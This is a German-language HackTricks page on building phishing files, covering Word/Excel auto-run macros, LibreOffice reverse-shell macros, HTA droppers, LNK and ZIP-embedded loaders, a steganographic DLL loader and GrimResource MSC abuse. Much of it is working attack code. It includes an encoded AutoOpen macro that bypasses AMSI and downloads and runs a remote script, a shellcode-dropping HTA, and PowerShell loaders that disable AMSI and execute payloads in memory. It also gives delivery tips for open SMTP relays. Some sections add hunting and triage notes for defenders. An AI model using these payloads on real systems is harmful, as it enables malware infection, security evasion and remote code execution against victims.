# <span class="translation-source-anchor" id="phishing-files--documents"></span>Phishing-Dateien und -Dokumente

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="office-documents"></span>Office-Dokumente

Microsoft Word überprüft Dateidaten, bevor eine Datei geöffnet wird. Die Datenvalidierung erfolgt anhand des OfficeOpenXML-Standards in Form einer Identifizierung der Datenstruktur. Tritt bei der Identifizierung der Datenstruktur ein Fehler auf, wird die analysierte Datei nicht geöffnet.

Üblicherweise haben Word-Dateien mit Makros die Erweiterung `.docm`. Es ist jedoch möglich, die Dateierweiterung zu ändern und die Datei umzubenennen, ohne dabei die Ausführbarkeit der Makros zu beeinträchtigen.\
Eine RTF-Datei unterstützt beispielsweise von Haus aus keine Makros. Eine in RTF umbenannte DOCM-Datei wird jedoch von Microsoft Word verarbeitet und kann Makros ausführen.\
Dieselben internen Abläufe und Mechanismen gelten für alle Programme der Microsoft Office-Suite (Excel, PowerPoint usw.).

Mit dem folgenden Befehl können Sie prüfen, welche Erweiterungen von einigen Office-Programmen ausgeführt werden:

```bash
assoc | findstr /i "word excel powerp"
```

Auch DOCX-Dateien, die auf eine Remotevorlage verweisen (Datei – Optionen – Add-Ins – Verwalten: Vorlagen – Los), die Makros enthält, können Makros „ausführen“.

### <span class="translation-source-anchor" id="external-image-load"></span>Externes Laden von Bildern

Gehen Sie zu: _Einfügen --> Schnellbausteine --> Feld_\
_**Kategorien**: Verknüpfungen und Verweise, **Feldnamen**: IncludePicture und **Dateiname oder URL**:_ http://<ip>/whatever

![Office-Dokumente – Externes Laden von Bildern: Gehen Sie zu: Einfügen -- Schnellbausteine -- Feld](<../../images/image (155).png>)

Informationen zur Analyse eines erhaltenen Dokuments statt zur Erstellung eines Dokuments finden Sie unter [VBA-Makroanalyse: Junk-Code und UserForms](../basic-forensic-methodology/specific-software-file-type-tricks/office-file-analysis.md#vba-macro-analysis-junk-code-and-userforms).

### <span class="translation-source-anchor" id="macros-backdoor"></span>Hintertür über Makros

Mit Makros lässt sich beliebiger Code aus dem Dokument ausführen.

#### <span class="translation-source-anchor" id="autoload-functions"></span>Autoload-Funktionen

Je häufiger sie vorkommen, desto wahrscheinlicher werden sie von der Antiviren-Software erkannt.

- AutoOpen()
- Document_Open()

#### <span class="translation-source-anchor" id="macros-code-examples"></span>Beispiele für Makrocode

```vba
Sub AutoOpen()
    CreateObject("WScript.Shell").Exec ("powershell.exe -nop -Windowstyle hidden -ep bypass -enc JABhACAAPQAgACcAUwB5AHMAdABlAG0ALgBNAGEAbgBhAGcAZQBtAGUAbgB0AC4AQQB1AHQAbwBtAGEAdABpAG8AbgAuAEEAJwA7ACQAYgAgAD0AIAAnAG0AcwAnADsAJAB1ACAAPQAgACcAVQB0AGkAbABzACcACgAkAGEAcwBzAGUAbQBiAGwAeQAgAD0AIABbAFIAZQBmAF0ALgBBAHMAcwBlAG0AYgBsAHkALgBHAGUAdABUAHkAcABlACgAKAAnAHsAMAB9AHsAMQB9AGkAewAyAH0AJwAgAC0AZgAgACQAYQAsACQAYgAsACQAdQApACkAOwAKACQAZgBpAGUAbABkACAAPQAgACQAYQBzAHMAZQBtAGIAbAB5AC4ARwBlAHQARgBpAGUAbABkACgAKAAnAGEAewAwAH0AaQBJAG4AaQB0AEYAYQBpAGwAZQBkACcAIAAtAGYAIAAkAGIAKQAsACcATgBvAG4AUAB1AGIAbABpAGMALABTAHQAYQB0AGkAYwAnACkAOwAKACQAZgBpAGUAbABkAC4AUwBlAHQAVgBhAGwAdQBlACgAJABuAHUAbABsACwAJAB0AHIAdQBlACkAOwAKAEkARQBYACgATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAKQAuAGQAbwB3AG4AbABvAGEAZABTAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADkAMgAuADEANgA4AC4AMQAwAC4AMQAxAC8AaQBwAHMALgBwAHMAMQAnACkACgA=")
End Sub
```

```vba
Sub AutoOpen()

  Dim Shell As Object
  Set Shell = CreateObject("wscript.shell")
  Shell.Run "calc"

End Sub
```

```vba
Dim author As String
author = oWB.BuiltinDocumentProperties("Author")
With objWshell1.Exec("powershell.exe -nop -Windowsstyle hidden -Command-")
 .StdIn.WriteLine author
 .StdIn.WriteBlackLines 1
```

```vba
Dim proc As Object
Set proc = GetObject("winmgmts:\\.\root\cimv2:Win32_Process")
proc.Create "powershell <beacon line generated>
```

#### <span class="translation-source-anchor" id="excel-workbook_open-with-payload-fragments-in-cells"></span>Excel `Workbook_Open` mit Payload-Fragmenten in Zellen

Ein `.xlsm`-Makro kann eine codierte ausführbare Datei in Arbeitsblattzellen statt im VBA-Quellcode speichern. Im beschriebenen Beispiel ruft `Workbook_Open` eine Routine auf, die Base64 ab `Sheets("Sheet 1").Range("D11")` zeilenweise zusammenfügt, bis eine leere Zelle erreicht ist, die Daten dekodiert, unter `%ProgramData%` speichert und die Datei startet. Das Makro muss aktiviert sein oder automatisch ausgeführt werden dürfen; der Auszug zeigt nur die Rekonstruktion aus Zellen, nicht die Hilfsfunktionen zum Dekodieren und Schreiben der Datei.<sup>[[17]](#references)[[18]](#references)</sup>

```vba
Set payload_range = Sheets("Sheet 1").Range("D11")
Do While payload_range.Value <> ""
    base64_payload = base64_payload & payload_range.Value
    Set payload_range = payload_range.Offset(1, 0)
Loop
```

Die gemeldete Routine schreibt die Datei und startet sie nur, wenn `Dir(payload) = ""`. Wenn dieser Pfad bereits vorhanden ist, überspringt sie beide Aktionen bei allen folgenden Öffnungen.<sup>[[17]](#references)</sup>

#### <span class="translation-source-anchor" id="manually-remove-metadata"></span>Metadaten manuell entfernen

Gehen Sie zu **Datei > Informationen > Dokument prüfen > Dokument prüfen**. Dadurch wird der Dokumentinspektor geöffnet. Klicken Sie neben **Dokumenteigenschaften und persönliche Informationen** auf **Prüfen** und anschließend auf **Alle entfernen** .

#### <span class="translation-source-anchor" id="doc-extension"></span>DOC-Erweiterung

Wenn Sie fertig sind, wählen Sie das Dropdown-Menü **Dateityp** aus und ändern Sie das Format von **`.docx`** in **Word 97–2003 `.doc`**.\
Tun Sie dies, weil Sie **Makros nicht in einer `.docx`-Datei speichern können** und die makrofähige Erweiterung **`.docm`** einen **schlechten Ruf** **hat** (z. B. das Vorschaubild ein riesiges `!` zeigt und einige Web-/E-Mail-Gateways solche Dateien vollständig blockieren). Daher ist die **veraltete Erweiterung `.doc` der beste Kompromiss**.

#### <span class="translation-source-anchor" id="malicious-macros-generators"></span>Generatoren für schädliche Makros

- macOS
  - [**macphish**](https://github.com/cldrn/macphish)
  - [**Mythischer Makrogenerator**](https://github.com/cedowens/Mythic-Macro-Generator)

## <span class="translation-source-anchor" id="libreoffice-odt-auto-run-macros-basic"></span>LibreOffice-ODT-Makros mit automatischer Ausführung (Basic)

LibreOffice-Writer-Dokumente können Basic-Makros enthalten und diese beim Öffnen der Datei automatisch ausführen, indem das Makro an das Ereignis **Dokument öffnen** gebunden wird (Extras → Anpassen → Ereignisse → Dokument öffnen → Makro…).<sup>[[1]](#references)</sup> Ein einfaches Makro für eine Reverse Shell sieht so aus:

```vb
Sub Shell
    Shell("cmd /c powershell -enc BASE64_PAYLOAD"""")
End Sub
```

Beachten Sie die doppelten Anführungszeichen (`""`) innerhalb der Zeichenfolge – LibreOffice Basic verwendet sie, um wörtliche Anführungszeichen zu maskieren. Daher bleiben bei Payloads, die mit `...==""")` enden, sowohl der innere Befehl als auch das Shell-Argument korrekt abgegrenzt.

Tipps zur Übermittlung:

- Speichern Sie die Datei als `.odt` und binden Sie das Makro an das Dokumentereignis, damit es sofort beim Öffnen ausgeführt wird.
- Verwenden Sie beim E-Mail-Versand mit `swaks` die Option `--attach @resume.odt` (das `@` ist erforderlich, damit die Dateibytes und nicht die Dateinamen-Zeichenfolge als Anhang gesendet werden). Dies ist entscheidend, wenn SMTP-Server missbraucht werden, die beliebige `RCPT TO`-Empfänger ohne Validierung akzeptieren.

## <span class="translation-source-anchor" id="hta-files"></span>HTA-Dateien

Eine HTA ist ein Windows-Programm, das **HTML und Skriptsprachen (wie VBScript und JScript) kombiniert**. Es erzeugt die Benutzeroberfläche und wird als Anwendung mit „vollständigem Vertrauen“ ausgeführt, ohne den Einschränkungen des Sicherheitsmodells eines Browsers zu unterliegen.

Eine HTA wird mit **`mshta.exe`** ausgeführt, das üblicherweise zusammen mit **Internet Explorer** **installiert** wird. Dadurch ist **`mshta` von IE abhängig**. Wurde IE also deinstalliert, können HTAs nicht mehr ausgeführt werden.

```html
<--! Basic HTA Execution -->
<html>
  <head>
    <title>Hello World</title>
  </head>
  <body>
    <h2>Hello World</h2>
    <p>This is an HTA...</p>
  </body>

  <script language="VBScript">
    Function Pwn()
      Set shell = CreateObject("wscript.Shell")
      shell.run "calc"
    End Function

    Pwn
  </script>
</html>
```

```html
<--! Cobal Strike generated HTA without shellcode -->
<script language="VBScript">
  Function var_func()
  	var_shellcode = "<shellcode>"

  	Dim var_obj
  	Set var_obj = CreateObject("Scripting.FileSystemObject")
  	Dim var_stream
  	Dim var_tempdir
  	Dim var_tempexe
  	Dim var_basedir
  	Set var_tempdir = var_obj.GetSpecialFolder(2)
  	var_basedir = var_tempdir & "\" & var_obj.GetTempName()
  	var_obj.CreateFolder(var_basedir)
  	var_tempexe = var_basedir & "\" & "evil.exe"
  	Set var_stream = var_obj.CreateTextFile(var_tempexe, true , false)
  	For i = 1 to Len(var_shellcode) Step 2
  	    var_stream.Write Chr(CLng("&H" & Mid(var_shellcode,i,2)))
  	Next
  	var_stream.Close
  	Dim var_shell
  	Set var_shell = CreateObject("Wscript.Shell")
  	var_shell.run var_tempexe, 0, true
  	var_obj.DeleteFile(var_tempexe)
  	var_obj.DeleteFolder(var_basedir)
  End Function

  var_func
  self.close
</script>
```

## <span class="translation-source-anchor" id="fake-attachment-cards-in-html-email"></span>Gefälschte Anhangskarten in HTML-E-Mails

Eine HTML-E-Mail kann die native Vorschaukarte eines Anbieters für Anhänge nachahmen, ohne einen echten Anhang mitzuführen. Talos beobachtete eine Gmail-Karte, die aus vier Base64-kodierten Inline-PNG-MIME-Teilen zusammengesetzt war. Das gesamte visuelle Bedienelement war in einem einzigen Anker eingeschlossen, und ein Empfängerwert in `?m=<target-id>` ermöglichte das Tracking einzelner Empfänger. Der Link begann mit `//` statt mit `http://` oder `https://`. Browser lösen diese protokollrelative Form auf, URL-Extraktoren, die nur vollständig qualifizierte URLs erkennen, können sie jedoch übersehen.<sup>[[11]](#references)</sup>

Untersuchen Sie während der Analyse den rohen MIME-Inhalt, statt der gerenderten Anhangsliste zu vertrauen. Rekonstruieren Sie, wie die Inline-Bildteile die visuelle Karte bilden, identifizieren Sie den sie umschließenden Anker und normalisieren Sie protokollrelative `href`-Werte, bevor Sie URLs extrahieren.<sup>[[11]](#references)</sup>

Tests zur Spoofing-Abwehr für Envelope- und Header-Absender sowie zur DMARC-Ausrichtung finden Sie unter [Gegenmaßnahmen gegen SMTP-Mail-Spoofing](../../network-services-pentesting/pentesting-smtp/index.html#spf-pass-with-an-unaligned-visible-sender).

## <span class="translation-source-anchor" id="forcing-ntlm-authentication"></span>NTLM-Authentifizierung erzwingen

Es gibt mehrere Möglichkeiten, die **NTLM-Authentifizierung „remote“ zu erzwingen**. Beispielsweise könnten **unsichtbare Bilder** in E-Mails oder HTML eingefügt werden, auf das der Benutzer zugreift (sogar HTTP-MitM?). Oder senden Sie dem Opfer die **Adresse von Dateien** , die eine **Authentifizierung** **auslösen** , wenn es **den Ordner öffnet.**

**Weitere Ideen finden Sie auf den folgenden Seiten:**


{{#ref}}
../../windows-hardening/active-directory-methodology/printers-spooler-service-abuse.md
{{#endref}}


{{#ref}}
../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### NTLM-Relay

Denken Sie daran: Sie können nicht nur den Hash oder die Authentifizierung stehlen, sondern auch **NTLM-Relay-Angriffe durchführen**:

- [**NTLM-Relay-Angriffe**](../pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#ntlm-relay-attack)
- [**AD CS ESC8 (NTLM-Relay zu Zertifikaten)**](../../windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8)

## <span class="translation-source-anchor" id="lnk-to-ftpexe-local-command-staging"></span>LNK zu `ftp.exe`: lokale Befehle bereitstellen

Eine Verknüpfung kann `ftp.exe -s:icon.ico` mit einer Text-Befehlsdatei starten, die durch eine Bilddateiendung getarnt ist.<sup>[[12]](#references)</sup> Die Option `-s:` liest lokale FTP-Befehle; unter Windows 8 und höher muss diese Datei UTF-8-codiert sein.<sup>[[13]](#references)</sup> Eine Zeile, die mit `!` beginnt, führt einen lokalen Befehl über `cmd /c` aus, ohne diesen Befehl an einen FTP-Server zu senden. Für diesen lokalen Ausführungspfad ist keine FTP-Verbindung erforderlich.<sup>[[14]](#references)</sup> In der beschriebenen Angriffskette führte das FTP-Skript zu einer zweiten Befehlsdatei. Die vollständige `!`-Zeile ist entscheidend: `!more res.ico` zeigt die Datei lediglich an, während eine Pipe zu `cmd` ihren Inhalt ausführt.<sup>[[12]](#references)[[14]](#references)</sup>

In derselben Angriffskette wurde eine wiederkehrende Aufgabe verwendet, um eine beschreibbare Befehlsdatei erneut einzulesen, statt für jedes Update eine neue ausführbare Datei zu installieren. Die Aufgabenaktion lautete `conhost --headless cmd /c more C:\Users\Public\Music\err.log|cmd`; die Datei enthielt einen Befehl, der beim Ausführen Anweisungen abrief. Eine verwandte Variante lud vor einem geplanten Ausführungstermin eine Ersatz-Befehlsdatei herunter. Die Datei muss vorhanden und lesbar sein, wenn die Aufgabe ausgelöst wird; `conhost` führt die Aufgabe nicht mit höheren Rechten als dem konfigurierten Benutzertoken aus.<sup>[[12]](#references)</sup> Informationen zur Funktionsweise von Aufgaben finden Sie unter [Ausführung geplanter Aufgaben](../../windows-hardening/lateral-movement/atexec.md).

## <span class="translation-source-anchor" id="vhdx-shortcut-with-hidden-msi-and-decoy-document"></span>VHDX-Verknüpfung mit versteckter MSI-Datei und Köderdokument

Ein eingebundenes VHDX kann eine sichtbare LNK-Datei anzeigen und gleichzeitig eine MSI-Datei sowie eine gefälschte Tabellenkalkulation im selben Volume verbergen. In der beschriebenen Angriffskette verwendete die LNK-Datei `cmd.exe /c Visa_Details.msi & Attachment-2.xls`. Der Trenner `&` öffnet das Köderdokument auch dann, wenn der Installationsbefehl fehlschlägt; das Öffnen des Dokuments beweist nicht, dass die Installation erfolgreich war. Dies ist eine Bereitstellungsvariante der [Ausführung von MSI-Custom-Actions](../../windows-hardening/windows-local-privilege-escalation/create-msi-with-wix.md), aber für sich genommen keine Rechteausweitung durch MSI.<sup>[[12]](#references)</sup>

Bei dieser MSI kombiniert `CustomAction.Type` **194** eine in der Tabelle `Binary` gespeicherte EXE-Datei (**2**) mit den Flags „Rückgabecode ignorieren“ (**64**) und „asynchron“ (**128**). Die Kombination **64 + 128** bedeutet, dass Windows Installer nicht wartet, bis die EXE-Datei fertig ausgeführt ist; das Flag 128 allein würde bis zum Ende der Sequenz warten.<sup>[[15]](#references)[[16]](#references)</sup> Prüfen Sie die `Source` der Aktion anhand der Tabelle `Binary` sowie ihre Position in `InstallExecuteSequence`, bevor Sie die Ausführung dieser eingebetteten EXE-Datei zuschreiben.<sup>[[12]](#references)[[15]](#references)</sup> Ein [WebDAV-UNC-Pfad kann eine Remote-MSI-Datei bereitstellen](../../network-services-pentesting/pentesting-web/put-method-webdav.md#remote-msi-from-a-webdav-unc-path), doch das ist ein anderer Einstiegspunkt.

## <span class="translation-source-anchor" id="lnk-loaders--zip-embedded-payloads-fileless-chain"></span>LNK-Loader + in ZIP eingebettete Payloads (filelose Angriffskette)

Hochwirksame Kampagnen liefern ein ZIP-Archiv mit zwei legitimen Täuschungsdokumenten (PDF/DOCX) und einer schädlichen .lnk-Datei. Der Trick: Der eigentliche PowerShell-Loader ist nach einer eindeutigen Markierung in den Rohdaten des ZIP-Archivs gespeichert, und die .lnk-Datei extrahiert und startet ihn vollständig im Arbeitsspeicher.<sup>[[2]](#references)</sup>

Typischer Ablauf des PowerShell-Einzeilers in der .lnk-Datei:

1) Das ursprüngliche ZIP-Archiv an üblichen Speicherorten suchen: Desktop, Downloads, Dokumente, %TEMP%, %ProgramData% und im übergeordneten Verzeichnis des aktuellen Arbeitsverzeichnisses.
2) Die ZIP-Bytes einlesen und eine fest codierte Markierung finden (z. B. xFIQCV). Alles nach der Markierung ist die eingebettete PowerShell-Payload.
3) Das ZIP-Archiv nach %ProgramData% kopieren, dort entpacken und das Täuschungsdokument .docx öffnen, um einen legitimen Eindruck zu erwecken.
4) AMSI für den aktuellen Prozess umgehen: `[System.Management.Automation.AmsiUtils]::amsiInitFailed = $true`
5) Die nächste Stufe entwirren (z. B. alle #-Zeichen entfernen) und im Arbeitsspeicher ausführen.

PowerShell-Grundgerüst zum Extrahieren und Ausführen der eingebetteten Stufe:

```powershell
$marker   = [Text.Encoding]::ASCII.GetBytes('xFIQCV')
$paths    = @(
  "$env:USERPROFILE\Desktop", "$env:USERPROFILE\Downloads", "$env:USERPROFILE\Documents",
  "$env:TEMP", "$env:ProgramData", (Get-Location).Path, (Get-Item '..').FullName
)
$zip = Get-ChildItem -Path $paths -Filter *.zip -ErrorAction SilentlyContinue -Recurse | Sort-Object LastWriteTime -Descending | Select-Object -First 1
if(-not $zip){ return }
$bytes = [IO.File]::ReadAllBytes($zip.FullName)
$idx   = [System.MemoryExtensions]::IndexOf($bytes, $marker)
if($idx -lt 0){ return }
$stage = $bytes[($idx + $marker.Length) .. ($bytes.Length-1)]
$code  = [Text.Encoding]::UTF8.GetString($stage) -replace '#',''
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
Invoke-Expression $code
```

Hinweise
- Bei der Bereitstellung werden häufig Subdomains seriöser PaaS-Anbieter missbraucht (z. B. *.herokuapp.com); Payloads können dabei nur unter bestimmten Bedingungen ausgeliefert werden (etwa harmlose ZIP-Dateien abhängig von IP/UA).
- Die nächste Stufe entschlüsselt häufig Base64-/XOR-Shellcode und führt ihn über Reflection.Emit + VirtualAlloc aus, um Spuren auf der Festplatte zu minimieren.

Persistenz in derselben Angriffskette
- COM-TypeLib-Hijacking des Microsoft-Webbrowser-Steuerelements, sodass IE/Explorer oder jede andere App, die es einbettet, die Payload automatisch erneut startet.<sup>[[2]](#references)[[4]](#references)</sup> Details und sofort nutzbare Befehle finden Sie hier:

{{#ref}}
../../windows-hardening/windows-local-privilege-escalation/com-hijacking.md
{{#endref}}

Hunting/IOCs
- ZIP-Dateien, deren Archivdaten durch die ASCII-Markierungszeichenfolge (z. B. xFIQCV) ergänzt wurden.
- .lnk-Datei, die übergeordnete Verzeichnisse und Benutzerordner durchsucht, um das ZIP-Archiv zu finden, und ein Täuschungsdokument öffnet.
- AMSI-Manipulation über `[System.Management.Automation.AmsiUtils]::amsiInitFailed`.
- Lange laufende Geschäftskorrespondenz-Threads, die mit Links auf vertrauenswürdigen PaaS-Domains enden.

## <span class="translation-source-anchor" id="lnk-decoy-first-staging--scheduled-task-persistence--trusted-cpl-side-loading"></span>LNK-Staging mit Täuschungsdokument zuerst → Persistenz über geplante Aufgabe → vertrauenswürdiges CPL-Side-Loading

Ein weiteres wiederkehrendes Muster ist eine **`.lnk`, die sich als Dokument ausgibt** und sofort einen harmlosen Köder öffnet, während sie im Hintergrund die eigentliche Angriffskette vorbereitet.<sup>[[3]](#references)</sup>

Beobachteter Ablauf:
1. Die Verknüpfung **gibt sich als PDF aus** und verwendet `conhost.exe` oder einen ähnlichen Proxy, um einen verschleierten PowerShell-Downloader zu starten.
2. PowerShell zerlegt offensichtliche Tokens (`iw''r`, `g''c''i`, `r''e''n`, `c''p''i`, `&(g''cm sch*)`), sodass einfache Erkennungen, die nach `iwr`, `gci`, `ren`, `cpi` oder `schtasks` suchen, den Befehl übersehen.
3. Der Stager lädt zuerst das **Täuschungsdokument herunter**, öffnet es für das Opfer und rekonstruiert anschließend im Hintergrund die schädlichen Dateien.
4. Payloads können mit **unauffälligen Dateiendungen** versehen und anschließend durch Entfernen von Füllzeichen umbenannt werden, sodass offensichtliche `.exe`-/`.cpl`-Artefakte erst später sichtbar werden.
5. Die Persistenz wird durch eine **minutenbasiert geplante Aufgabe** eingerichtet, die eine vertrauenswürdige Host-Binärdatei aus einem benutzerschreibbaren Pfad startet.

Minimale Hinweise zur Erkennung dieses Musters:

```powershell
# Suspicious split-token PowerShell seen in LNK chains
iw''r
r''e''n
&(g''cm sch*) /create /Sc minute /tn GoogleErrorReport /tr "$env:PUBLIC\Fondue"
```

Ein typisches Staging-Layout, auf das man achten sollte:
- `C:\Users\Public\<decoy>.pdf`
- `C:\Users\Public\<trusted>.exe`
- `C:\Users\Public\<malicious>.cpl` oder `.dll`
- `C:\Windows\Tasks\<blob>.dat`

### <span class="translation-source-anchor" id="why-the-second-stage-is-stealthy"></span>Warum die zweite Stufe schwer zu erkennen ist

In der Fallstudie von Rapid7 startete die geplante Aufgabe wiederholt **`Fondue.exe`** aus `C:\Users\Public\`. Da **`APPWIZ.cpl`** daneben abgelegt war und **`RunFODW`** exportierte, lud die vertrauenswürdige Microsoft-Binärdatei die Angreifer-CPL per DLL-Side-Loading anstelle der legitimen Systemkopie.

Die CPL führt anschließend Folgendes aus:
- Liest einen **AES-256-CBC** -Datenblock aus `C:\Windows\Tasks\editor.dat`
- Entschlüsselt ihn mithilfe von **Windows CNG / `bcrypt.dll`**
- Reserviert ausführbaren Speicher und kopiert den entschlüsselten Shellcode hinein
- Führt ihn indirekt aus, indem der Shellcode-Zeiger als Callback für **`EnumUILanguagesW`** übergeben wird

Dieser letzte Schritt sollte separat untersucht werden: Malware vermeidet häufig einen direkten Sprung wie `((void(*)())buf)()` und missbraucht stattdessen eine **legitime WinAPI-Funktion, die einen Callback entgegennimmt** , um die Ausführung zu übertragen.

Die entschlüsselte Payload dieser Kampagne war **Donut** -Shellcode, der anschließend die finale PE-Datei vollständig im Speicher abbildete und **AMSI/WLDP/ETW** im aktuellen Prozess patchte, bevor die Ausführung übergeben wurde. Ausführlichere Hinweise zu Side-Loading und speicherresidenter Nachbearbeitung finden Sie hier:

{{#ref}}
../../windows-hardening/windows-local-privilege-escalation/dll-hijacking/README.md
{{#endref}}

{{#ref}}
../../windows-hardening/av-bypass.md
{{#endref}}

Praktische Ansatzpunkte für die Suche:
- `.lnk`, das `powershell.exe` oder `conhost.exe` startet, gefolgt von einem sichtbaren Täuschdokument.
- Kurzlebige Downloads nach **`C:\Users\Public\`** , gefolgt von unmittelbaren Umbenennungen von Dateien mit unsinnigen Endungen.
- Geplante Aufgaben mit unauffälligen Namen wie `GoogleErrorReport`, die aus **benutzerschreibbaren Verzeichnissen** ausgeführt werden.
- Vertrauenswürdige Binärdateien, die **`.cpl` / `.dll`** -Dateien aus demselben Verzeichnis außerhalb des Systempfads laden.
- Base64-Textblöcke, die unter **`C:\Windows\Tasks\`** gespeichert und anschließend vom per Side-Loading geladenen Modul ausgelesen werden.

Informationen zum direkten Laden von Applets aus der Ferne anstelle des lokalen CPL-Sideloadings finden Sie unter [Systemsteuerungs-Applets über WebDAV](../../network-services-pentesting/pentesting-web/put-method-webdav.md#remote-control-panel-applets-over-webdav).

## <span class="translation-source-anchor" id="steganography-delimited-payloads-in-images-powershell-stager"></span>Mit Steganografie abgegrenzte Payloads in Bildern (PowerShell-Stager)

Aktuelle Loader-Ketten liefern ein verschleiertes JavaScript/VBS aus, das einen Base64-PowerShell-Stager dekodiert und ausführt. Dieser Stager lädt ein Bild (häufig ein GIF) herunter, das eine Base64-codierte .NET-DLL als Klartext zwischen eindeutigen Start- und Endmarkierungen verbirgt. Das Skript sucht nach diesen Trennzeichen (in freier Wildbahn beobachtete Beispiele: «<<sudo_png>> … <<sudo_odt>>>»), extrahiert den Text dazwischen, dekodiert ihn mit Base64 zu Bytes, lädt die Assembly in den Speicher und ruft eine bekannte Einstiegsmethode mit der C2-URL auf.<sup>[[5]](#references)</sup>

Ablauf
- Stufe 1: Archivierter JS/VBS-Dropper → dekodiert eingebettetes Base64 → startet einen PowerShell-Stager mit -nop -w hidden -ep bypass.
- Stufe 2: PowerShell-Stager → lädt ein Bild herunter, extrahiert markerbegrenztes Base64, lädt die .NET-DLL in den Speicher und ruft ihre Methode (z. B. VAI) mit der C2-URL und Optionen auf.
- Stufe 3: Der Loader ruft die finale Payload ab und injiziert sie typischerweise per Process Hollowing in eine vertrauenswürdige Binärdatei (meist MSBuild.exe).<sup>[[7]](#references)[[8]](#references)</sup> Hier erfahren Sie mehr über Process Hollowing und die Ausführung über vertrauenswürdige Hilfsprogramme:

{{#ref}}
../../reversing/common-api-used-in-malware.md
{{#endref}}

PowerShell-Beispiel zum Extrahieren einer DLL aus einem Bild und zum Aufrufen einer .NET-Methode im Speicher:

<details>
<summary>PowerShell-Extraktor und -Loader für Steganografie-Payloads</summary>

```powershell
# Download the carrier image and extract a Base64 DLL between custom markers, then load and invoke it in-memory
param(
  [string]$Url    = 'https://example.com/payload.gif',
  [string]$StartM = '<<sudo_png>>',
  [string]$EndM   = '<<sudo_odt>>',
  [string]$EntryType = 'Loader',
  [string]$EntryMeth = 'VAI',
  [string]$C2    = 'https://c2.example/payload'
)
$img = (New-Object Net.WebClient).DownloadString($Url)
$start = $img.IndexOf($StartM)
$end   = $img.IndexOf($EndM)
if($start -lt 0 -or $end -lt 0 -or $end -le $start){ throw 'markers not found' }
$b64 = $img.Substring($start + $StartM.Length, $end - ($start + $StartM.Length))
$bytes = [Convert]::FromBase64String($b64)
$asm = [Reflection.Assembly]::Load($bytes)
$type = $asm.GetType($EntryType)
$method = $type.GetMethod($EntryMeth, [Reflection.BindingFlags] 'Public,Static,NonPublic')
$null = $method.Invoke($null, @($C2, $env:PROCESSOR_ARCHITECTURE))
```

</details>

Hinweise
- Dies ist ATT&CK T1027.003 (Steganografie/Verbergen durch Marker).<sup>[[6]](#references)</sup> Die Marker unterscheiden sich je nach Kampagne.
- Vor dem Laden der Assembly werden häufig AMSI-/ETW-Umgehung und String-Entschleierung eingesetzt.
- Suche: Heruntergeladene Bilder nach bekannten Trennzeichen durchsuchen; PowerShell identifizieren, das auf Bilder zugreift und unmittelbar Base64-Blobs dekodiert.

Siehe auch Tools für Steganografie und Extraktionstechniken:

{{#ref}}
../../stego/workflow/README.md#quick-triage-checklist
{{#endref}}

## <span class="translation-source-anchor" id="jsvbs-droppers--base64-powershell-staging"></span>JS/VBS-Dropper → Base64-PowerShell-Staging

Eine wiederkehrende erste Stufe ist eine kleine, stark verschleierte `.js`- oder `.vbs`-Datei, die in einem Archiv ausgeliefert wird. Ihr einziger Zweck besteht darin, eine eingebettete Base64-Zeichenfolge zu dekodieren und PowerShell mit `-nop -w hidden -ep bypass` zu starten, um die nächste Stufe über HTTPS einzuleiten.<sup>[[5]](#references)</sup>

Grundlegende Logik (abstrahiert):
- Inhalt der eigenen Datei auslesen
- Ein Base64-Blob zwischen Füllzeichenfolgen lokalisieren
- Zu ASCII-PowerShell dekodieren
- Mit `wscript.exe`/`cscript.exe` ausführen und `powershell.exe` aufrufen

Hinweise für die Suche
- Archivierte JS/VBS-Anhänge, die `powershell.exe` starten und `-enc`/`FromBase64String` in der Befehlszeile enthalten.
- `wscript.exe`, das `powershell.exe -nop -w hidden` aus Benutzer-Temp-Verzeichnissen startet.

## <span class="translation-source-anchor" id="msc-documents-as-execution-containers-grimresource"></span>MSC-Dokumente als Ausführungscontainer (GrimResource)

Microsoft-Management-Console-Dateien (`.msc`) sind XML-Konsolendefinitionen, die normalerweise mit `mmc.exe` geöffnet werden. **GrimResource** missbraucht einen Verweis in einer `StringTable` auf eine `apds.dll`-Ressource mit einem alten XSS-Primitiv, sodass beim Öffnen der manipulierten Konsole durch einen Benutzer JavaScript innerhalb von `mmc.exe` ausgeführt wird. Beobachtete Samples kombinierten eine auf `transformNode` basierende Verschleierung mit **DotNetToJScript** , um eine .NET-Payload ohne den üblichen Office-Makro-Weg zu instanziieren.<sup>[[9]](#references)</sup>

Behandeln Sie eine nicht vertrauenswürdige MSC-Datei bei der statischen Triage als Text und **klicken Sie nicht** doppelt darauf:<sup>[[9]](#references)</sup>

```bash
file lure.msc
xmllint --format lure.msc > lure.formatted.xml
grep -Eina 'apds\.dll|res://|StringTable|transformNode|ActiveXObject|FromBase64String' lure.formatted.xml
strings -el lure.msc | grep -Ei 'powershell|cmd\.exe|http|base64'
```

Aussagekräftige Laufzeit-Indikatoren sind, wenn `mmc.exe` die CLR oder Skriptkomponenten lädt, Netzwerkverbindungen herstellt oder `powershell.exe`, `cmd.exe`, `wscript.exe`, `cscript.exe`, `mshta.exe`, `rundll32.exe` oder eine unerwartete ausführbare Datei startet. Das Format ist legitim. Daher sollten Erkennungsmechanismen **Herkunft + verdächtige XML-/Skriptinhalte + Verhalten von `mmc.exe`** miteinander korrelieren, statt alle MSC-Dateien zu blockieren.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="pdfqr-redirectors-and-payload-gating"></span>PDF-/QR-Weiterleitungen und Payload-Steuerung

